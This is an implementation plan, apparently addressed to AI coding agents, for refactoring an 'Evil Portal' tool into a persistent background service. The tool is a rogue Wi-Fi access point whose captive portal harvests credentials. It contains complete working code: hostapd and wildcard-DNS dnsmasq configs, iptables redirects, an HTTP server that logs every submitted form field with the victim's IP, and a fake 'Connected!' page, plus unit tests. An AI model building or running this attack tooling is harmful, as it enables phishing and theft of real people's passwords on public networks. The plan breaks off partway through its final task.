# Evil Portal Persistent Background Service — Implementation Plan

> **For agentic workers:** REQUIRED SUB-SKILL: Use superpowers:subagent-driven-development (recommended) or superpowers:executing-plans to implement this plan task-by-task. Steps use checkbox (`- [ ]`) syntax for tracking.

**Goal:** Extract evil portal runtime state into `EvilPortalRuntime(BackgroundServiceRuntime)` so the AP keeps running after the user exits the tool screen, with OK to stop and status-bar icon while active.

**Architecture:** A new `flint/wifi/evil_portal_runtime.py` singleton holds all live state (running, credentials, http_server, processes) and lifecycle logic (start/stop). `evil_portal.py` becomes a thin UI shell that delegates to the singleton; `deinit` becomes a no-op. On re-entry, `init()` checks `EVIL_PORTAL_RUNTIME.running` and navigates directly to the STATUS view if the portal is active.

**Tech Stack:** Python stdlib (`http.server`, `threading`), `flint.core.background_service.BackgroundServiceRuntime`, `@flint_background_service` decorator.

---

## File Map

| File | Action | Responsibility |
|------|--------|----------------|
| `flint/wifi/evil_portal_runtime.py` | **Create** | Live state + lifecycle (start/stop/add_credential), HTTP handler, `EVIL_PORTAL_RUNTIME` singleton |
| `tools/wifi/evil_portal.py` | **Modify** | UI only — delegates all state to `EVIL_PORTAL_RUNTIME` |
| `tests/test_evil_portal_runtime.py` | **Create** | Unit tests for `EvilPortalRuntime` |
| `tests/test_evil_portal_tool.py` | **Modify** | Reset runtime fixture, update attribute paths, add persistence tests |

---

## Task 1: Create `EvilPortalRuntime` — state + scaffold

**Files:**
- Create: `flint/wifi/evil_portal_runtime.py`
- Create: `tests/test_evil_portal_runtime.py`

- [ ] **Step 1: Write the failing tests**

```python
# tests/test_evil_portal_runtime.py
import os
os.environ["FLINT_MOCK_HAL"] = "1"

import pytest
from flint.hal.factory import get_hal
from flint.core.context import FlintContext
from flint.wifi.evil_portal_runtime import EvilPortalRuntime, EVIL_PORTAL_RUNTIME


@pytest.fixture
def rt():
    r = EvilPortalRuntime.__new__(EvilPortalRuntime)
    r._status_icons = None
    r._running = False
    r._ssid = ""
    r._iface = ""
    r._template_key = ""
    r._template_html = ""
    r._allow_internet = False
    r._credentials = []
    r._error = None
    r._http_server = None
    import threading
    r._lock = threading.Lock()
    return r


@pytest.fixture
def ctx():
    return FlintContext(hal=get_hal())


def test_singleton_exists():
    assert EVIL_PORTAL_RUNTIME is not None


def test_should_autostart_returns_false(rt, ctx):
    assert rt.should_autostart(ctx) is False


def test_running_starts_false(rt):
    assert rt.running is False


def test_credentials_starts_empty(rt):
    assert rt.credentials == []


def test_error_starts_none(rt):
    assert rt.error is None


def test_icon_is_wifi_glyph():
    assert EvilPortalRuntime._ICON == chr(0xF1EB)
```

- [ ] **Step 2: Run tests — expect ImportError**

```bash
FLINT_MOCK_HAL=1 .venv/bin/pytest tests/test_evil_portal_runtime.py -v
```
Expected: `ModuleNotFoundError: No module named 'flint.wifi'`

- [ ] **Step 3: Create `flint/wifi/__init__.py` and `flint/wifi/evil_portal_runtime.py`**

```bash
touch flint/wifi/__init__.py
```

```python
# flint/wifi/evil_portal_runtime.py
"""Process-wide singleton for the Evil Portal background service."""
from __future__ import annotations

import http.server
import json
import threading
import urllib.parse
from datetime import datetime, timezone
from pathlib import Path
from typing import Any

from flint.core.background_service import BackgroundServiceRuntime
from flint.core.service_registry import flint_background_service


_SUCCESS_PAGE = (
    "<!DOCTYPE html><html><head><meta charset='UTF-8'><title>Connected</title>"
    "<style>body{font-family:sans-serif;background:#fff;display:flex;"
    "justify-content:center;align-items:center;height:100vh;margin:0;text-align:center}"
    "</style></head><body><div>"
    "<h2 style='color:#1a73e8'>&#10003; Connected!</h2>"
    "<p>You are now connected to the internet.</p>"
    "</div></body></html>"
)


class _PortalHTTPHandler(http.server.BaseHTTPRequestHandler):
    portal_html: str = ""
    capture_cb: Any = None

    def log_message(self, fmt: str, *args: object) -> None:
        pass

    def _send_html(self, body: str, code: int = 200) -> None:
        encoded = body.encode()
        self.send_response(code)
        self.send_header("Content-Type", "text/html; charset=utf-8")
        self.send_header("Content-Length", str(len(encoded)))
        self.end_headers()
        self.wfile.write(encoded)

    def do_GET(self) -> None:  # noqa: N802
        captive_paths = {
            "/generate_204", "/gen_204", "/hotspot-detect.html",
            "/ncsi.txt", "/connecttest.txt", "/redirect",
            "/success.txt", "/canonical.html", "/fwlink",
        }
        if self.path in captive_paths or self.path.startswith("/generate_204"):
            self.send_response(302)
            self.send_header("Location", "http://192.168.4.1/")
            self.end_headers()
            return
        self._send_html(self.__class__.portal_html)

    def do_POST(self) -> None:  # noqa: N802
        length = int(self.headers.get("Content-Length", 0))
        body = self.rfile.read(length).decode(errors="replace")
        fields = dict(urllib.parse.parse_qsl(body))
        cb = self.__class__.capture_cb
        if cb is not None:
            cb(self.client_address[0], fields)
        self._send_html(_SUCCESS_PAGE)


@flint_background_service
class EvilPortalRuntime(BackgroundServiceRuntime):
    _ICON = chr(0xF1EB)  # fa-wifi

    def __init__(self) -> None:
        super().__init__()
        self._running = False
        self._ssid = ""
        self._iface = ""
        self._template_key = ""
        self._template_html = ""
        self._allow_internet = False
        self._credentials: list[dict] = []
        self._error: str | None = None
        self._http_server: http.server.HTTPServer | None = None
        self._lock = threading.Lock()

    @property
    def running(self) -> bool:
        return self._running

    @property
    def ssid(self) -> str:
        return self._ssid

    @property
    def iface(self) -> str:
        return self._iface

    @property
    def template(self) -> str:
        return self._template_key

    @property
    def allow_internet(self) -> bool:
        return self._allow_internet

    @property
    def error(self) -> str | None:
        return self._error

    @property
    def credentials(self) -> list[dict]:
        with self._lock:
            return list(self._credentials)

    def should_autostart(self, ctx: Any) -> bool:
        return False

    def autostart(self, ctx: Any) -> None:
        pass


EVIL_PORTAL_RUNTIME = EvilPortalRuntime()
```

- [ ] **Step 4: Run tests — expect all pass**

```bash
FLINT_MOCK_HAL=1 .venv/bin/pytest tests/test_evil_portal_runtime.py -v
```
Expected: 7 passed

- [ ] **Step 5: Commit**

```bash
git add flint/wifi/__init__.py flint/wifi/evil_portal_runtime.py tests/test_evil_portal_runtime.py
git commit -m "feat(portal): scaffold EvilPortalRuntime background service singleton"
```

---

## Task 2: Implement `add_credential()` and `stop()` in the runtime

**Files:**
- Modify: `flint/wifi/evil_portal_runtime.py`
- Modify: `tests/test_evil_portal_runtime.py`

- [ ] **Step 1: Add failing tests for `add_credential` and `stop`**

Append to `tests/test_evil_portal_runtime.py`:

```python
def test_add_credential_stores_entry(rt, ctx):
    rt.add_credential("192.168.1.100", {"email": "a@b.com", "password": "s3cr3t"}, ctx)
    creds = rt.credentials
    assert len(creds) == 1
    assert creds[0]["ip"] == "192.168.1.100"
    assert creds[0]["fields"]["email"] == "a@b.com"
    assert "timestamp" in creds[0]


def test_add_credential_multiple(rt, ctx):
    rt.add_credential("10.0.0.1", {"user": "alice"}, ctx)
    rt.add_credential("10.0.0.2", {"user": "bob"}, ctx)
    assert len(rt.credentials) == 2


def test_add_credential_concurrent_unique_keys(rt, ctx):
    import threading
    keys: list = []
    keys_lock = threading.Lock()
    original_set = ctx.hal.storage_set

    def tracking_set(c, tid, key, val):
        with keys_lock:
            keys.append(key)
        return original_set(c, tid, key, val)

    ctx.hal.storage_set = tracking_set
    barrier = threading.Barrier(6)

    def do_capture(ip: str) -> None:
        barrier.wait()
        rt.add_credential(ip, {"pass": "x"}, ctx)

    threads = [threading.Thread(target=do_capture, args=(f"10.0.0.{i}",)) for i in range(5)]
    for t in threads:
        t.start()
    barrier.wait()
    for t in threads:
        t.join()

    assert len(set(keys)) == len(keys), f"duplicate storage keys: {keys}"


def test_stop_idempotent(rt, ctx):
    rt.stop(ctx)
    rt.stop(ctx)  # must not raise


def test_stop_clears_running(rt, ctx):
    rt._running = True
    rt.stop(ctx)
    assert rt.running is False


def test_stop_does_not_use_pkill_f(rt, ctx):
    exec_calls: list = []
    ctx.hal.sys_exec = lambda argv: exec_calls.append(list(argv)) or (0, "")
    rt.stop(ctx)
    pkill_f = [c for c in exec_calls if c and c[0] == "pkill" and "-f" in c]
    assert not pkill_f, f"pkill -f is unsafe, found: {pkill_f}"


def test_stop_flushes_iptables(rt, ctx):
    exec_calls: list = []
    ctx.hal.sys_exec = lambda argv: exec_calls.append(list(argv)) or (0, "")
    rt.stop(ctx)
    flush = [c for c in exec_calls if "nat" in c and "-F" in c]
    assert flush, f"iptables -t nat -F must be called on stop; got: {exec_calls}"


def test_stop_restores_network_via_systemctl(rt, ctx):
    exec_calls: list = []
    ctx.hal.sys_exec = lambda argv: exec_calls.append(list(argv)) or (0, "")
    rt.stop(ctx)
    restarts = [c for c in exec_calls if c and c[0] == "systemctl" and "restart" in c]
    known = {"NetworkManager", "networking", "dhcpcd"}
    assert {c[-1] for c in restarts} & known, f"must restart network service; got: {exec_calls}"


def test_stop_resets_ip_forward_when_allow_internet(rt, ctx):
    rt._allow_internet = True
    exec_calls: list = []
    ctx.hal.sys_exec = lambda argv: exec_calls.append(list(argv)) or (0, "")
    rt.stop(ctx)
    reset = [c for c in exec_calls if "ip_forward" in " ".join(c) and "=0" in " ".join(c)]
    assert reset, f"sysctl ip_forward=0 must be called; got: {exec_calls}"


def test_stop_does_not_reset_ip_forward_when_no_internet(rt, ctx):
    rt._allow_internet = False
    exec_calls: list = []
    ctx.hal.sys_exec = lambda argv: exec_calls.append(list(argv)) or (0, "")
    rt.stop(ctx)
    reset = [c for c in exec_calls if "ip_forward" in " ".join(c)]
    assert not reset, f"ip_forward must not be touched; got: {exec_calls}"
```

- [ ] **Step 2: Run — expect failures**

```bash
FLINT_MOCK_HAL=1 .venv/bin/pytest tests/test_evil_portal_runtime.py -v
```
Expected: ~10 failures (`AttributeError: 'EvilPortalRuntime' object has no attribute 'add_credential'`)

- [ ] **Step 3: Implement `add_credential` and `stop` in the runtime**

Add to `EvilPortalRuntime` class in `flint/wifi/evil_portal_runtime.py` (before `should_autostart`):

```python
    def add_credential(self, ip: str, fields: dict, ctx: Any) -> None:
        entry = {
            "timestamp": datetime.now(timezone.utc).isoformat(),
            "ip": ip,
            "fields": fields,
        }
        with self._lock:
            self._credentials.append(entry)
            key = f"cred_{len(self._credentials)}"
        if ctx is not None:
            ctx.hal.storage_set(ctx, "evil_portal", key, json.dumps(entry))

    def stop(self, ctx: Any) -> None:
        self._running = False
        if self._http_server is not None:
            try:
                self._http_server.server_close()
            except Exception:
                pass
            self._http_server = None
        if ctx is None:
            self._remove_icon()
            return
        hal = ctx.hal
        self._kill_by_pidfile("/tmp/flint_portal/hostapd.pid", ctx)
        self._kill_by_pidfile("/tmp/flint_portal/dnsmasq.pid", ctx)
        hal.sys_exec(["iptables", "-t", "nat", "-F"])
        hal.sys_exec(["ip", "addr", "flush", "dev", self._iface])
        if self._allow_internet:
            hal.sys_exec(["sysctl", "-w", "net.ipv4.ip_forward=0"])
        for service in ("NetworkManager", "networking", "dhcpcd"):
            code, _ = hal.sys_exec(["systemctl", "restart", service])
            if code == 0:
                break
        self._remove_icon()

    def _kill_by_pidfile(self, pidfile: str, ctx: Any) -> None:
        try:
            pid = Path(pidfile).read_text().strip()
            if pid.isdigit():
                ctx.hal.sys_exec(["kill", pid])
            Path(pidfile).unlink(missing_ok=True)
        except (FileNotFoundError, OSError):
            pass
```

- [ ] **Step 4: Run — expect all pass**

```bash
FLINT_MOCK_HAL=1 .venv/bin/pytest tests/test_evil_portal_runtime.py -v
```
Expected: all passed

- [ ] **Step 5: Commit**

```bash
git add flint/wifi/evil_portal_runtime.py tests/test_evil_portal_runtime.py
git commit -m "feat(portal): implement add_credential and stop in EvilPortalRuntime"
```

---

## Task 3: Implement `start()` and `_setup_network` in the runtime

**Files:**
- Modify: `flint/wifi/evil_portal_runtime.py`
- Modify: `tests/test_evil_portal_runtime.py`

- [ ] **Step 1: Add failing tests**

Append to `tests/test_evil_portal_runtime.py`:

```python
def test_setup_network_raises_on_hostapd_failure(rt, ctx):
    from pathlib import Path as _Path
    _Path("/tmp/flint_portal").mkdir(parents=True, exist_ok=True)
    rt._ssid = "TestNet"
    rt._iface = "wlan0"
    rt._allow_internet = False

    def mock_exec(argv):
        if argv and argv[0] == "hostapd":
            return (1, "hostapd: command not found")
        return (0, "")

    ctx.hal.sys_exec = mock_exec
    rt._write_config = lambda path, content: None
    with pytest.raises(RuntimeError, match="hostapd"):
        rt._setup_network(ctx)


def test_setup_network_raises_on_dnsmasq_failure(rt, ctx):
    from pathlib import Path as _Path
    _Path("/tmp/flint_portal").mkdir(parents=True, exist_ok=True)
    rt._ssid = "TestNet"
    rt._iface = "wlan0"
    rt._allow_internet = False

    def mock_exec(argv):
        if argv and argv[0] == "dnsmasq":
            return (1, "dnsmasq: not found")
        return (0, "")

    ctx.hal.sys_exec = mock_exec
    rt._write_config = lambda path, content: None
    with pytest.raises(RuntimeError, match="dnsmasq"):
        rt._setup_network(ctx)


def test_setup_network_raises_on_ip_link_failure(rt, ctx):
    from pathlib import Path as _Path
    _Path("/tmp/flint_portal").mkdir(parents=True, exist_ok=True)
    rt._ssid = "TestNet"
    rt._iface = "wlan0"
    rt._allow_internet = False

    def mock_exec(argv):
        if argv and argv[0] == "ip":
            return (1, "RTNETLINK answers: Operation not permitted")
        return (0, "")

    ctx.hal.sys_exec = mock_exec
    rt._write_config = lambda path, content: None
    with pytest.raises(RuntimeError):
        rt._setup_network(ctx)


def test_setup_network_bind_interfaces_in_dnsmasq_conf(rt, ctx):
    from pathlib import Path as _Path
    _Path("/tmp/flint_portal").mkdir(parents=True, exist_ok=True)
    rt._ssid = "TestNet"
    rt._iface = "wlan0"
    rt._allow_internet = False
    written: dict = {}
    rt._write_config = lambda path, content: written.update({path: content})
    ctx.hal.sys_exec = lambda argv: (0, "")
    try:
        rt._setup_network(ctx)
    except Exception:
        pass
    assert "bind-interfaces" in written.get("/tmp/flint_portal/dnsmasq.conf", "")


def test_setup_network_no_masquerade_without_internet(rt, ctx):
    from pathlib import Path as _Path
    _Path("/tmp/flint_portal").mkdir(parents=True, exist_ok=True)
    rt._ssid = "TestNet"
    rt._iface = "wlan0"
    rt._allow_internet = False
    exec_calls: list = []
    rt._write_config = lambda path, content: None
    ctx.hal.sys_exec = lambda argv: exec_calls.append(list(argv)) or (0, "")
    try:
        rt._setup_network(ctx)
    except Exception:
        pass
    assert not [c for c in exec_calls if "MASQUERADE" in c]


def test_setup_network_masquerade_with_internet(rt, ctx):
    from pathlib import Path as _Path
    _Path("/tmp/flint_portal").mkdir(parents=True, exist_ok=True)
    rt._ssid = "TestNet"
    rt._iface = "wlan0"
    rt._allow_internet = True
    exec_calls: list = []
    rt._write_config = lambda path, content: None
    ctx.hal.sys_exec = lambda argv: exec_calls.append(list(argv)) or (0, "")
    try:
        rt._setup_network(ctx)
    except Exception:
        pass
    assert [c for c in exec_calls if "MASQUERADE" in c]


def test_start_sets_running_true(rt, ctx):
    import unittest.mock
    with unittest.mock.patch.object(rt, "_start_portal"):
        rt.start(ssid="Net", iface="wlan0", template_key="google",
                 template_html="<html/>", allow_internet=False, ctx=ctx)
    assert rt.running is True


def test_start_stores_ssid_and_iface(rt, ctx):
    import unittest.mock
    with unittest.mock.patch.object(rt, "_start_portal"):
        rt.start(ssid="MyNet", iface="wlan1", template_key="google",
                 template_html="<html/>", allow_internet=False, ctx=ctx)
    assert rt.ssid == "MyNet"
    assert rt.iface == "wlan1"


def test_start_noop_when_already_running(rt, ctx):
    import unittest.mock
    rt._running = True
    rt._ssid = "OldNet"
    with unittest.mock.patch.object(rt, "_start_portal") as mock_sp:
        rt.start(ssid="NewNet", iface="wlan0", template_key="google",
                 template_html="<html/>", allow_internet=False, ctx=ctx)
    mock_sp.assert_not_called()
    assert rt.ssid == "OldNet"
```

- [ ] **Step 2: Run — expect failures**

```bash
FLINT_MOCK_HAL=1 .venv/bin/pytest tests/test_evil_portal_runtime.py::test_start_sets_running_true -v
```
Expected: `AttributeError: 'EvilPortalRuntime' object has no attribute 'start'`

- [ ] **Step 3: Implement `start`, `_start_portal`, `_setup_network`, `_run_http_server`, `_write_config`, `_checked_exec`**

Add to `EvilPortalRuntime` in `flint/wifi/evil_portal_runtime.py` (before `should_autostart`):

```python
    def start(
        self,
        ssid: str,
        iface: str,
        template_key: str,
        template_html: str,
        allow_internet: bool,
        ctx: Any,
    ) -> None:
        if self._running:
            return
        self._ssid = ssid
        self._iface = iface
        self._template_key = template_key
        self._template_html = template_html
        self._allow_internet = allow_internet
        self._error = None
        self._credentials = []
        self._running = True
        self._add_icon()
        threading.Thread(target=self._start_portal, args=(ctx,), daemon=True).start()

    def _start_portal(self, ctx: Any) -> None:
        try:
            self._setup_network(ctx)
            self._run_http_server(ctx)
        except Exception as exc:
            self._error = str(exc)
        finally:
            self._running = False
            self._remove_icon()
            if ctx is not None:
                ctx.hal.sys_exec(["iptables", "-t", "nat", "-F"])

    def _checked_exec(self, argv: list[str], ctx: Any) -> str:
        code, out = ctx.hal.sys_exec(argv)
        if code != 0:
            raise RuntimeError(f"{argv[0]} failed (exit {code}): {out[:80]}")
        return out

    def _setup_network(self, ctx: Any) -> None:
        hal = ctx.hal
        hostapd_conf = (
            f"interface={self._iface}\n"
            f"driver=nl80211\n"
            f"ssid={self._ssid}\n"
            "hw_mode=g\nchannel=6\nmacaddr_acl=0\nauth_algs=1\nignore_broadcast_ssid=0\n"
        )
        hal.sys_exec(["mkdir", "-p", "/tmp/flint_portal"])
        self._write_config("/tmp/flint_portal/hostapd.conf", hostapd_conf)

        dnsmasq_conf = (
            f"interface={self._iface}\n"
            "bind-interfaces\n"
            "dhcp-range=192.168.4.2,192.168.4.20,255.255.255.0,24h\n"
            "dhcp-option=3,192.168.4.1\ndhcp-option=6,192.168.4.1\n"
            "address=/#/192.168.4.1\n"
            "no-resolv\nno-poll\n"
        )
        self._write_config("/tmp/flint_portal/dnsmasq.conf", dnsmasq_conf)

        self._checked_exec(["ip", "link", "set", self._iface, "up"], ctx)
        self._checked_exec(["ip", "addr", "flush", "dev", self._iface], ctx)
        self._checked_exec(["ip", "addr", "add", "192.168.4.1/24", "dev", self._iface], ctx)

        code, out = hal.sys_exec([
            "hostapd", "-B", "-P", "/tmp/flint_portal/hostapd.pid",
            "/tmp/flint_portal/hostapd.conf",
        ])
        if code != 0:
            raise RuntimeError(f"hostapd failed: {out[:80]}")

        code, out = hal.sys_exec([
            "dnsmasq", "--conf-file=/tmp/flint_portal/dnsmasq.conf",
            "--pid-file=/tmp/flint_portal/dnsmasq.pid",
        ])
        if code != 0:
            raise RuntimeError(f"dnsmasq failed: {out[:80]}")

        self._checked_exec(["iptables", "-t", "nat", "-F"], ctx)
        self._checked_exec([
            "iptables", "-t", "nat", "-A", "PREROUTING",
            "-i", self._iface, "-p", "tcp", "--dport", "80",
            "-j", "DNAT", "--to-destination", "192.168.4.1:80",
        ], ctx)
        self._checked_exec([
            "iptables", "-t", "nat", "-A", "PREROUTING",
            "-i", self._iface, "-p", "udp", "--dport", "53",
            "-j", "DNAT", "--to-destination", "192.168.4.1:53",
        ], ctx)
        if self._allow_internet:
            self._checked_exec(["sysctl", "-w", "net.ipv4.ip_forward=1"], ctx)
            self._checked_exec(
                ["iptables", "-t", "nat", "-A", "POSTROUTING", "-j", "MASQUERADE"], ctx
            )

    def _write_config(self, path: str, content: str) -> None:
        with open(path, "w") as fh:
            fh.write(content)

    def _run_http_server(self, ctx: Any) -> None:
        capture_cb = lambda ip, fields: self.add_credential(ip, fields, ctx)  # noqa: E731
        portal_html = self._template_html

        class _Handler(_PortalHTTPHandler):
            pass

        _Handler.portal_html = portal_html
        _Handler.capture_cb = capture_cb

        try:
            self._http_server = http.server.HTTPServer(("0.0.0.0", 80), _Handler)
        except (PermissionError, OSError) as exc:
            raise RuntimeError(f"Cannot bind port 80: {exc}. Run flint as root.") from exc

        self._http_server.timeout = 0.5
        while self._running:
            self._http_server.handle_request()
```

- [ ] **Step 4: Run all runtime tests**

```bash
FLINT_MOCK_HAL=1 .venv/bin/pytest tests/test_evil_portal_runtime.py -v
```
Expected: all passed

- [ ] **Step 5: Commit**

```bash
git add flint/wifi/evil_portal_runtime.py tests/test_evil_portal_runtime.py
git commit -m "feat(portal): implement start, _setup_network, _run_http_server in EvilPortalRuntime"
```

---

## Task 4: Update `evil_portal.py` to delegate to the runtime

**Files:**
- Modify: `tools/wifi/evil_portal.py`

The goal: `evil_portal.py` becomes a thin UI shell. All runtime state and lifecycle logic delegates to `EVIL_PORTAL_RUNTIME`.

- [ ] **Step 1: Replace the top of `evil_portal.py` — imports and constants**

Remove `_SUCCESS_PAGE` (moved to runtime). Keep `_ASSETS_DIR`, `_load_templates`, `_TEMPLATES`, `_TEMPLATE_KEYS`. Remove the `_PortalHTTPHandler` class entirely. Add the runtime import.

Replace the imports block and remove `_SUCCESS_PAGE` and `_PortalHTTPHandler`:

```python
# tools/wifi/evil_portal.py
"""
Evil Portal — rogue AP with captive portal for credential capture.

Flow: hostapd (AP) → dnsmasq (DHCP + wildcard DNS) → iptables (redirect port 80)
      → embedded Python HTTP server → credentials saved to loot/.

All subprocess calls use argv[] — no shell=True, no string interpolation.
"""
from __future__ import annotations

from pathlib import Path
from typing import Any

from PIL import Image

from flint.core.dependency import Dependency
from flint.core.nav_mixin import NavigationMixin
from flint.core.tool import flint_tool
from flint.display.config import ScaledDraw, _default_font
from flint.ui.screens.param_screen import ParamScreen, ParamDef
from flint.ui.key_hints import render_key_hints, HINT_H
from flint.display.theme import (
    ERROR,
    SUCCESS,
    WARNING,
    STONE_400,
)
from flint.ui.theme import Theme
from flint.wifi.evil_portal_runtime import EVIL_PORTAL_RUNTIME

_ASSETS_DIR = Path(__file__).parent / "assets"


def _load_templates() -> dict[str, str]:
    return {
        p.stem: p.read_text(encoding="utf-8")
        for p in sorted(_ASSETS_DIR.glob("*.html"))
    }


_TEMPLATES: dict[str, str] = _load_templates()
_TEMPLATE_KEYS = list(_TEMPLATES.keys())

_HEADER_H = 18
_ROW_H = 14
```

- [ ] **Step 2: Replace `EvilPortalTool.__init__` — remove runtime state**

```python
    def __init__(self) -> None:
        self._param_screen: ParamScreen | None = None
        self._screen_idx = 0
        self._creds_scroll = 0
```

- [ ] **Step 3: Replace `init` and `deinit`**

```python
    def init(self, ctx: Any) -> None:
        self._ctx = ctx
        EVIL_PORTAL_RUNTIME.bind_status_icons(ctx.status_icons)
        self._screen_idx = 0
        self._creds_scroll = 0

        if EVIL_PORTAL_RUNTIME.running:
            self._nav_init("STATUS")
        else:
            self._nav_init("CONFIG")
            ifaces = ctx.hal.sys_net_interfaces() or ["wlan0"]
            default_iface = ifaces[0]
            self._param_screen = ParamScreen(
                title="Evil Portal",
                params=[
                    ParamDef(key="ssid", label="SSID", type="string", default="Free Wifi"),
                    ParamDef(key="template", label="Template", type="enum",
                             default=_TEMPLATE_KEYS[0], choices=_TEMPLATE_KEYS),
                    ParamDef(key="iface", label="Iface", type="iface",
                             default=default_iface, choices=ifaces),
                    ParamDef(key="allow_internet", label="Internet", type="bool",
                             default=False),
                ],
            )

    def deinit(self, ctx: Any) -> None:
        pass
```

- [ ] **Step 4: Replace `_on_key_config` — call `EVIL_PORTAL_RUNTIME.start()`**

```python
    def _on_key_config(self, ctx: Any, key: str) -> str | None:
        if self._param_screen is None:
            return None
        result = self._param_screen.on_key(key)
        if result == "RUN":
            if EVIL_PORTAL_RUNTIME.running:
                return None
            v = self._param_screen.values
            template_key = str(v["template"])
            template_html = _TEMPLATES.get(template_key, list(_TEMPLATES.values())[0])
            EVIL_PORTAL_RUNTIME.start(
                ssid=str(v["ssid"]),
                iface=str(v["iface"]),
                template_key=template_key,
                template_html=template_html,
                allow_internet=bool(v["allow_internet"]),
                ctx=ctx,
            )
            self._screen_idx = 0
            self._nav_push("STATUS")
        elif result == "BACK" or key == "BACK":
            return self._nav_pop()
        return None
```

- [ ] **Step 5: Replace `_on_key_status` — BACK exits, OK stops**

```python
    def _on_key_status(self, ctx: Any, key: str) -> str | None:
        if key == "RIGHT":
            self._screen_idx = (self._screen_idx + 1) % 2
        elif key == "LEFT":
            self._screen_idx = (self._screen_idx - 1) % 2
        elif key == "OK":
            EVIL_PORTAL_RUNTIME.stop(ctx)
            return self._nav_pop()
        elif key == "BACK":
            return self._nav_pop()
        elif key == "DOWN" and self._screen_idx == 1:
            with EVIL_PORTAL_RUNTIME._lock:
                creds = list(EVIL_PORTAL_RUNTIME._credentials)
            total_rows = sum(len(e["fields"]) for e in creds)
            self._creds_scroll = min(self._creds_scroll + 1, max(0, total_rows - 1))
        elif key == "UP" and self._screen_idx == 1:
            self._creds_scroll = max(self._creds_scroll - 1, 0)
        return None
```

- [ ] **Step 6: Update render methods to read from `EVIL_PORTAL_RUNTIME`**

Replace `_render_status_main`:

```python
    def _render_status_main(self, draw: ScaledDraw, img: Image.Image, _t: Theme) -> None:
        font_sm = _default_font(_t.font_size_xs)
        self._render_header(draw, img, "EVIL PORTAL ●○", _t)

        y = _HEADER_H + 6
        running = EVIL_PORTAL_RUNTIME.running
        error = EVIL_PORTAL_RUNTIME.error
        ssid = EVIL_PORTAL_RUNTIME.ssid
        template = EVIL_PORTAL_RUNTIME.template
        credentials = EVIL_PORTAL_RUNTIME.credentials

        status_color = SUCCESS if running else _t.muted
        status_text = "RUNNING" if running else "STOPPED"
        draw.text((4, y), f"Status: {status_text}", fill=status_color, font=font_sm)
        y += 14

        if error:
            for chunk in [error[i:i+44] for i in range(0, min(len(error), 88), 44)]:
                draw.text((4, y), chunk, fill=ERROR, font=font_sm)
                y += 13

        draw.text((4, y), f"SSID:     {ssid}", fill=_t.fg, font=font_sm)
        y += 14
        draw.text((4, y), f"Template: {template}", fill=_t.fg, font=font_sm)
        y += 14

        cred_count = len(credentials)
        last = credentials[-1] if credentials else None

        cred_color = WARNING if cred_count else _t.muted
        draw.text((4, y), f"Creds: {cred_count}", fill=cred_color, font=font_sm)
        y += 14

        if last:
            y += 2
            draw.rectangle([2, y - 1, img.width - 2, y + 26], fill=_t.muted)
            draw.text((4, y), f"IP: {last['ip']}", fill=_t.fg, font=font_sm)
            y += 13
            first_field = next(iter(last["fields"].items()), ("?", "?"))
            truncated = str(first_field[1])[:28]
            draw.text((4, y), f"{first_field[0]}: {truncated}", fill=WARNING, font=font_sm)

        action = "Stop" if running else "Back"
        render_key_hints(draw, img, [("◄ ►", "Screens"), ("OK", action), ("BACK", "Exit")],
                         text_color=_t.muted)
```

Replace `_render_creds_table`:

```python
    def _render_creds_table(self, draw: ScaledDraw, img: Image.Image, _t: Theme) -> None:
        font_sm = _default_font(_t.font_size_xs)
        self._render_header(draw, img, "EVIL PORTAL ○●", _t)

        content_y = _HEADER_H
        content_h = img.height - _HEADER_H - HINT_H

        draw.rectangle([0, content_y, img.width, content_y + _ROW_H], fill=_t.status_bg)
        draw.text((4, content_y + 2), "IP", fill=_t.muted, font=font_sm)
        draw.text((84, content_y + 2), "FIELD", fill=_t.muted, font=font_sm)
        draw.text((164, content_y + 2), "VALUE", fill=_t.muted, font=font_sm)
        content_y += _ROW_H

        creds = EVIL_PORTAL_RUNTIME.credentials

        rows: list[tuple[str, str, str]] = []
        for entry in creds:
            ip = entry["ip"]
            for k, v in entry["fields"].items():
                rows.append((ip, k[:10], str(v)[:18]))

        visible_h = content_h - _ROW_H
        max_rows = max(1, visible_h // _ROW_H)
        visible = rows[self._creds_scroll: self._creds_scroll + max_rows]

        from flint.display.theme import BG_ELEVATED, BG_SECONDARY
        for i, (ip, field, val) in enumerate(visible):
            ry = content_y + i * _ROW_H
            bg = BG_ELEVATED if i % 2 == 0 else BG_SECONDARY
            draw.rectangle([0, ry, img.width - 3, ry + _ROW_H - 1], fill=bg)
            draw.text((4, ry + 2), ip, fill=_t.fg, font=font_sm)
            draw.text((84, ry + 2), field, fill=_t.fg, font=font_sm)
            draw.text((164, ry + 2), val, fill=WARNING, font=font_sm)

        if len(rows) > max_rows and max_rows > 0:
            bar_h = max(4, content_h * max_rows // len(rows))
            bar_y = (
                _HEADER_H + _ROW_H
                + (content_h - _ROW_H - bar_h) * self._creds_scroll
                // max(1, len(rows) - max_rows)
            )
            draw.rectangle([img.width - 2, bar_y, img.width - 1, bar_y + bar_h], fill=STONE_400)

        if not rows:
            draw.text((4, content_y + 6), "No credentials captured yet.", fill=_t.muted, font=font_sm)

        render_key_hints(draw, img, [("◄ ►", "Screens"), ("▲▼", "Scroll")], text_color=_t.muted)
```

- [ ] **Step 7: Remove old implementation methods from the tool class**

Delete these methods entirely from `EvilPortalTool`:
- `_capture_credential`
- `_start_portal`
- `_checked_exec`
- `_setup_network`
- `_write_config`
- `_run_http_server`
- `_kill_by_pidfile`
- `_stop_portal`

- [ ] **Step 8: Run the existing tool tests — note what fails**

```bash
FLINT_MOCK_HAL=1 .venv/bin/pytest tests/test_evil_portal_tool.py -v 2>&1 | head -60
```
Expected: many failures referencing `tool._running`, `tool._capture_credential`, `tool._setup_network`, etc.

- [ ] **Step 9: Commit the tool changes (even with test failures)**

```bash
git add tools/wifi/evil_portal.py
git commit -m "feat(portal): delegate evil portal lifecycle to EvilPortalRuntime, deinit is now no-op"
```

---

## Task 5: Update `test_evil_portal_tool.py` for the new architecture

**Files:**
- Modify: `tests/test_evil_portal_tool.py`

- [ ] **Step 1: Add a `reset_runtime` autouse fixture at the top of the file**

Add after the existing imports:

```python
from flint.wifi.evil_portal_runtime import EVIL_PORTAL_RUNTIME

@pytest.fixture(autouse=True)
def reset_runtime():
    """Reset the process-wide singleton between tests."""
    EVIL_PORTAL_RUNTIME._running = False
    EVIL_PORTAL_RUNTIME._ssid = ""
    EVIL_PORTAL_RUNTIME._iface = ""
    EVIL_PORTAL_RUNTIME._template_key = ""
    EVIL_PORTAL_RUNTIME._template_html = ""
    EVIL_PORTAL_RUNTIME._allow_internet = False
    EVIL_PORTAL_RUNTIME._credentials = []
